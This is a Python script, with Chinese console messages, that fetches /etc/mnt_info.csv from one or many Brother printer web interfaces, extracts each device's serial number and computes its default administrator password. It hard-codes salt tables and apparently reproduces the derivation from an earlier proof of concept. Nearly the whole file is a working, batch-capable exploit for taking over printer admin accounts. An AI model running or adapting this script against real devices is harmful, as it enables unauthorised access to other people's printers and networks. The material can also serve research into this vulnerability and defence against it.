#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Batch fetch /etc/mnt_info.csv from base URLs, extract device serial number,
and compute Brother default admin password using local-only algorithm.

Usage examples:
  python3 get_default_pw.py -u http://192.168.1.8
  python3 get_default_pw.py -l urls.txt
  python3 get_default_pw.py -u http://192.168.1.8 -l urls.txt
"""

import argparse
import base64
import csv
import hashlib
import requests
from io import StringIO
from typing import Optional

# ---------------------------
# --- DEFAULT-PASSWORD ALGO (from your provided code)
# ---------------------------

SALT_LOOKUP_TABLE = [
    0x06, 0x1A, 0x80, 0x93, 0x90, 0x60, 0xA4, 0x18, 0x76, 0xA8, 0xFA, 0x98, 0x58, 0x25, 0x5F, 0xBA,
    0x24, 0xCF, 0xDD, 0xB6, 0xD0, 0xE3, 0x7A, 0x68, 0x41, 0x8B, 0x21, 0x15, 0x7E, 0x65, 0x70, 0x7F,
    0x8C, 0x91, 0x3B, 0xFC, 0x13, 0x4A, 0xBE, 0xD7, 0x6C, 0x99, 0xC3, 0xD1, 0x51, 0x35, 0xDF, 0x23,
    0xB0, 0x3F, 0x3D, 0x16, 0x29, 0xA1, 0x59, 0xCA, 0xA2, 0x5C, 0x43, 0x0B, 0xA5, 0x36, 0xF0, 0xFE,
    0x3E, 0xED, 0xF2, 0xE6, 0xEA, 0x54, 0x66, 0x7D, 0xEE, 0x3C, 0x50, 0xEF, 0x9E, 0xD3, 0xB1, 0xF7,
    0xAC, 0x5A, 0x6E, 0x12, 0x2A, 0x01, 0x46, 0x8F, 0x6B, 0x88, 0x0E, 0x52, 0xF9, 0x81, 0xA0, 0x02,
    0xC1, 0xF1, 0xE9, 0xC2, 0xF6, 0x33, 0xCB, 0xB3, 0x73, 0x17, 0xFD, 0x6F, 0xF4, 0xEC, 0x84, 0xC6,
    0x47, 0xCE, 0x9F, 0xD5, 0x92, 0x85, 0x53, 0x26, 0x27, 0x62, 0xEB, 0xAE, 0x3A, 0x1F, 0x0F, 0x94,
    0x95, 0x82, 0x8E, 0x42, 0x28, 0xB9, 0xBF, 0xAF, 0xD4, 0x48, 0xD9, 0xC5, 0x4C, 0x64, 0x2B, 0x8D,
    0xF8, 0xAA, 0xC4, 0x63, 0x87, 0xE4, 0x1D, 0xA6, 0x14, 0xCD, 0xBB, 0xC0, 0xE5, 0xDA, 0x37, 0xC9,
    0xE8, 0xB8, 0x67, 0xDC, 0x5D, 0xA7, 0xAD, 0x79, 0x44, 0xF3, 0x83, 0xA9, 0x1B, 0x96, 0x89, 0xAB,
    0x45, 0xBC, 0x1C, 0xB4, 0xE1, 0x20, 0x2F, 0x49, 0x22, 0x86, 0xDB, 0x4E, 0xE0, 0x9B, 0x10, 0x19,
    0x97, 0x61, 0x40, 0x78, 0x5E, 0x39, 0xCC, 0x0D, 0x09, 0x9D, 0x34, 0x0C, 0x2E, 0x0A, 0x77, 0x6D,
    0xDE, 0xC7, 0xD8, 0xA3, 0xE2, 0x56, 0xB5, 0x4B, 0x38, 0x74, 0x8A, 0xBD, 0x6A, 0x4F, 0x07, 0x03,
    0x05, 0xFF, 0xF5, 0x31, 0x1E, 0xE7, 0xD2, 0x2D, 0x69, 0xC8, 0x5B, 0xD6, 0x57, 0x75, 0x7C, 0xB2,
    0x72, 0xB7, 0x2C, 0xFB, 0x11, 0x9C, 0x7B, 0x32, 0x55, 0x30, 0x71, 0x04, 0x9A, 0x4D, 0x08, 0x100
]

SALT_DATA_TABLE = [
    "aiaFrJAn", "FuUcjKwa", "cMnDTitZ", "RuSfzwJC", "XXrLDVub", "znimXRSU", "dLdJgcZf", "rgm32u2x",
    "7HOLDhk'", "ENbuNZVy", "eCd6Ygyf", "gmLt2GuL", "5dhjHet3", "nPtN7h23", "47rdTTV7", "KAkaSzWh",
    "s3m7wwW2", "wtBGnGjn", "H3LyF$dd", "H6EtSew2", "D9N8iJBB", "tPT4ZKm3", "XEEV4tjf", "zDXx93rw",
    "HKkmbGjD", "ng5sLECe", "QrPVDngu", "LPMhpZe9", "uLzhjUwc", "Sa9QBKW2", "AfrPdj7y", "ujmt9s72",
    "n8Y7XrFx", "8xeRU7rW", "RUzpQznp", "%hU5RMxP", "ipaZKMEW", "chP5cHCy", "b5UJabgU", "WtZsF7VF",
    "xk8wg669", "gAVynzbw", "GuRgNxkm", "UBCAUb85", "CQgQhyfp", "fcEegCtB", "5LSpTNPN", "dzrQdahF",
    "kD4fHLhM", "mHQ6QAUg", "TjZ6kiAb", "5SMdwEK6", "RD2ytHHH", "XgQHBfBY", "6ZZRVbHx", "BNDUsFCC",
    "iSwrrtpr", "ucBFJbGj", "Nzs7rhKJ", "uHugTJX5", "aXN3FsUF", "uyHDwwUK", "tbnJTYje", "SmgfLZ2n",
    "4sXy9D8j", "YLVSee68", "3U5TbNNS", "QjYfTBKu", "T*8AF8dk", "F8xQDTrW", "Pyeda62U", "33sghDrE",
    "ThiW9Naz", "BU9TDd7k", "72sgwM&G", "VkV+uSUt", "HpTdi9jL", "G3AbGyAH", "zbW8YCSy", "eKB25SCe",
    "rbzpCtQN", "EZSRB966", "nJAxxUbS", "7GZRAG9E", "PaMCwYGQ", "TZy2AeYr", "jMgYEPUT", "6QAepcUc",
    "jdWU9pXy", "CeZs6T8g", "jEEDBNPn", "fCHg4V5W", "rTUUjyPG", "3L5SNJhr", "XbXK4Lg9", "ZcdGAzLH",
    "ANfMJ&6p", "S4URfyzc", "Pai9muCn", "Nei%6NwR", "BnUWBHg6", "FwGyWrux", "mwkuuGXX", "WR$LK5Qu",
    "Lxs4DgNM", "KAYMHcKy", "UnWYeeUp", "2cc3EzeX", "7nVPpdCd", "LDPgHa9b", "Yfwsz7zR", "tGhb9Ych",
    "Gxi4S8jC", "QEiWU2cm", "PFhyTxjN", "LrpTgGLw", "PUfziDzE", "ACbmRneN", "gYmjyNjF", "RuZctKSS",
    "k8KdHgDB", "pJEA3hSG", "X6rbghrk", "9mnbf3up", "4WU2hMHx", "TgmNEn45", "zRnQReEn", "DfsPzxsX",
    "UyScxhhw", "knEsS3CX", "xuPUKwFf", "Ks4nKt2z", "trBf!b67", "rhHgt4gX", "2N8sPf#d", "eFMjhMcB",
    "aWLeRu9M", "4MiN4D63", "5nG9jMGh", "SA5pnyQ6", "UnSQ94nx", "kPjzBBxy", "6CppHT3R", "3VPgRgiL",
    "cP9JJDJr", "MyMWzUMj", "xyG4ACEd", "dbnAbG8e", "RnHGYc6F", "ktCQnJWk", "XBt5Vxr2", "wH6iY9f9",
    "atB4eri8", "8SdHujf8", "inLRdn5s", "Fh3N*pWc", "Fb3XYtZz", "GADACWcS", "r8tsDgph", "EumHNmFg",
    "rRFKrK2x", "TQ9nUnNk", "P5hss6GX", "mX8ZSQtr", "BJMjyd7H", "EC7r5fEm", "TPjQpDaa", "SZeMDpfR",
    "XEDJeraW", "YYNTgsah", "6uupfWF!", "7RcTLwHX", "ycYr3dwT", "7VwCnTFQ", "JGF6iigf", "M72Kea4f",
    "ZxfZWbVb", "NcT3LGBV", "HBU68uaa", "UeHK4pnf", "sDjzNHHd", "CGjgeutc", "PC4JbuC2", "tNYQc7Xs",
    "RGNsJQhD", "HKEh2fba", "49x4PLUz", "N6MLNkY5", "NrMHeE9d", "j5NkznV4", "n8At3YKi", "ZnHwAEnZ",
    "3LnUmF8E", "RBXzdUpA", "FwGHBVej", "3wkkik7E", "fpyGnp2u", "ANBwfiPb", "Ztt8X9zG", "47K7QWix",
    "TzJfUdNY", "hpD?MEAm", "sJRh4Jni", "TyQUgEEH", "FBJnWWwx", "7cN3GH6e", "hWQhzFTN", "GamDhsgZ",
    "yXM4cZKt", "9BJPKtaC", "NVNpe4kJ", "uSyxGxbz", "h5zTpV3U", "TAajcQ4h", "VjYMEusS", "Wpj237VG",
    "yAjHYVVV", "Hb6k7Cwe", "yZbuDBEi", "S4wpBmZM", "DwFra8wk", "j#Pk5r9W", "PjkfS9WB", "gHf3YGA3",
    "ihDtdUCu", "KARzJDfR", "M7fApB5U", "MiD44gRC", "RdEM8y5W", "4GsGuPag", "pETQc4k2", "pZZu7Ras",
    "AJReAUBy", "EAMmQsWe", "BeC2XJi8", "PujT2eRf", "2UXLeAJu", "hMPbY3MQ", "QeawRP*p", "SbCbW9Tf",
    "EhNNtLyj", "B8RjceGs", "LaydmLeD", "JFR7T47f", "WCbAdTfm", "srN9gNSE", "gAn7h8Yp", "4PnTKVse",
    "HDxGwLsN", "tR8XUSRg", "wLe-3Xf8", "zH7cpxsd", "tCc5sWFX", "3hzTj5BS", "hLK6f&g4", "tCzzSsm7"
]

SUBSTITUTIONS = {
    'l': '#',
    'I': '$',
    'z': '%',
    'Z': '&',
    'b': '*',
    'q': '-',
    'O': ':',
    'o': '?',
    'v': '@',
    'y': '>',
}

def generate_default_password(serial: str, salt_lookup_index: int = 254, salt_data: Optional[bytes] = None) -> str:
    """
    Derive the default password from a serial using the same algorithm as the Ruby PoC.
    This function only computes locally and does not perform network actions.
    """
    if serial is None:
        raise ValueError("serial must be provided")

    serial_bytes = serial.encode('utf-8')[:16]  # serial[0..15]

    # choose salt_data (either provided directly or via lookup)
    if salt_data is None and salt_lookup_index != 0:
        if salt_lookup_index < 0 or salt_lookup_index >= len(SALT_LOOKUP_TABLE):
            raise ValueError("salt_lookup_index out of range")
        salt_table_index = SALT_LOOKUP_TABLE[salt_lookup_index]
        if salt_table_index < 0 or salt_table_index >= len(SALT_DATA_TABLE):
            raise ValueError("derived salt_table_index out of range")
        salt_entry = SALT_DATA_TABLE[salt_table_index]
        salt_data = salt_entry.encode('latin1')
    elif salt_data is not None:
        salt_data = salt_data if isinstance(salt_data, (bytes, bytearray)) else str(salt_data).encode('latin1')

    if len(salt_data) < 8:
        raise ValueError("salt_data must be at least 8 bytes long")

    # append bytes: salt_data[7]-1 ... salt_data[0]-1
    append_bytes = bytes([(salt_data[7] - 1) & 0xFF,
                          (salt_data[6] - 1) & 0xFF,
                          (salt_data[5] - 1) & 0xFF,
                          (salt_data[4] - 1) & 0xFF,
                          (salt_data[3] - 1) & 0xFF,
                          (salt_data[2] - 1) & 0xFF,
                          (salt_data[1] - 1) & 0xFF,
                          (salt_data[0] - 1) & 0xFF])

    buff = serial_bytes + append_bytes
    digest = hashlib.sha256(buff).digest()
    b64 = base64.b64encode(digest).decode('ascii')

    # take first 8 chars and apply substitutions
    result_chars = []
    for i in range(8):
        c = b64[i] if i < len(b64) else ''
        result_chars.append(SUBSTITUTIONS.get(c, c))
    return ''.join(result_chars)

# ---------------------------
# --- CSV fetch & extract
# ---------------------------

FIXED_PATH = "/etc/mnt_info.csv"

def fetch_csv_text(url: str, timeout: int = 6) -> Optional[str]:
    """Return CSV text or None on failure."""
    try:
        r = requests.get(url, timeout=timeout)
    except Exception as e:
        print(f"[错误] 请求失败 -> {url} : {e}")
        return None
    if not r.ok or not r.text:
        print(f"[❌] 请求失败 {r.status_code} -> {url}")
        return None
    # try to use declared encoding, fallback to latin1
    if r.encoding:
        try:
            return r.text
        except Exception:
            pass
    return r.content.decode('latin1', errors='replace')

def extract_first_serial_from_csv_text(csv_text: str) -> Optional[str]:
    """
    Given CSV text, find first header column that contains 'serial' (case-insensitive)
    and return the first non-empty value in that column.
    """
    reader = csv.reader(StringIO(csv_text))
    try:
        headers = next(reader)
    except StopIteration:
        return None
    # normalize headers and find index
    serial_idx = None
    for i, h in enumerate(headers):
        if h and "serial" in h.strip().lower():
            serial_idx = i
            break
    if serial_idx is None:
        # try looser matching: any header containing substring "serial"
        for i, h in enumerate(headers):
            if h and "serial" in h.lower():
                serial_idx = i
                break
    if serial_idx is None:
        return None

    for row in reader:
        if serial_idx < len(row):
            val = row[serial_idx].strip().strip('"').strip("'")
            if val:
                return val
    return None

def process_base_url(base_url: str):
    base_url = base_url.strip()
    if not base_url:
        return
    url = base_url.rstrip('/') + FIXED_PATH
    csv_text = fetch_csv_text(url)
    if not csv_text:
        return
    serial = extract_first_serial_from_csv_text(csv_text)
    if not serial:
        print(f"[⚠️] 未找到序列号字段 -> {url}")
        return
    try:
        pwd = generate_default_password(serial)
    except Exception as e:
        print(f"[错误] 计算默认密码失败 -> {base_url} : {e}")
        return
    print(f"[{base_url}] {serial} -> {pwd}")

# ---------------------------
# --- CLI
# ---------------------------

def main():
    parser = argparse.ArgumentParser(description="从 base URLs 提取序列号并计算 Brother 默认密码（本地计算）")
    parser.add_argument("-u", "--url", help="单个 base URL，例如 http://192.168.1.8")
    parser.add_argument("-l", "--list", help="txt 文件，每行一个 base URL (no path), 例如 urls.txt")
    args = parser.parse_args()

    if not args.url and not args.list:
        parser.error("必须指定 -u 或 -l（或两者）")

    urls = []
    if args.url:
        urls.append(args.url)
    if args.list:
        try:
            with open(args.list, encoding='utf-8') as f:
                for line in f:
                    line = line.strip()
                    if line:
                        urls.append(line)
        except Exception as e:
            print(f"[错误] 读取列表文件失败: {e}")
            return

    for base in urls:
        process_base_url(base)

if __name__ == "__main__":
    main()

